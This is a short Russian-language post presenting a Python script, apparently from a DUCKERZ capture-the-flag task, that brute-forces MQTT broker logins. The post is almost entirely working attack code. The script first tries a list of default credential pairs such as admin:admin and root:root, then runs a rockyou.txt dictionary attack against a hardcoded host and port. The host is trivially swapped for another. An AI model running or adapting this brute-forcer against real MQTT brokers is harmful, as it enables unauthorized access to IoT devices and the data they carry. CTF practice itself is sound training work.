Скрипт с задания CTF от DUCKERZ:
```python
  #!/usr/bin/env python3
  import paho.mqtt.client as mqtt
  import time
  import sys
  
  HOST = "tasks.duckerz.ru"
  PORT = 30015
  WORDLIST = "/usr/share/wordlists/rockyou.txt"
  
  def try_login(username, password):
      """Проверяет одну пару логин/пароль"""
      client = mqtt.Client()
      client.username_pw_set(username, password)
      client.connect_timeout = 2
      
      try:
          client.connect(HOST, PORT, keepalive=2)
          client.disconnect()
          print(f"[✓] FOUND! {username}:{password}")
          return True
      except Exception:
          return False
  
  print(f"[*] Starting MQTT brute force on {HOST}:{PORT}\n")
  
  # 1. Сначала проверяем пустой пароль и стандартные пары
  common = [
      ("", ""),
      ("admin", ""),
      ("admin", "admin"),
      ("mqtt", "mqtt"),
      ("test", "test"),
      ("device", "device"),
      ("duckerz", "duckerz"),
      ("guest", "guest"),
      ("root", ""),
      ("root", "root"),
      ("user", "user"),
      ("admin", "password"),
      ("admin", "123456"),
      ("admin", "qwerty"),
  ]
  
  for user, passwd in common:
      if try_login(user, passwd):
          sys.exit(0)
      print(f"[×] {user}:{passwd}")
  
  print("\n[*] No common credentials. Starting dictionary attack...\n")
  
  # 2. Брутим через rockyou.txt
  try:
      with open(WORDLIST, 'r', encoding='latin-1') as f:
          count = 0
          for password in f:
              password = password.strip()
              count += 1
              
              if count % 500 == 0:
                  print(f"[*] Tried {count} passwords...")
              
              # Пробуем admin:password
              if try_login("admin", password):
                  sys.exit(0)
              
              # Пробуем password:password (если логин такой же)
              if try_login(password, password):
                  sys.exit(0)
                  
  except KeyboardInterrupt:
      print("\n[!] Stopped by user")
      sys.exit(1)
  except FileNotFoundError:
      print(f"[!] Wordlist not found: {WORDLIST}")
      print("[!] Please download it or use another list")
  
  print("\n[*] Brute force completed. No credentials found.")
```
Очевидно, что это брутфорс данных подписчика через протокол mqtt
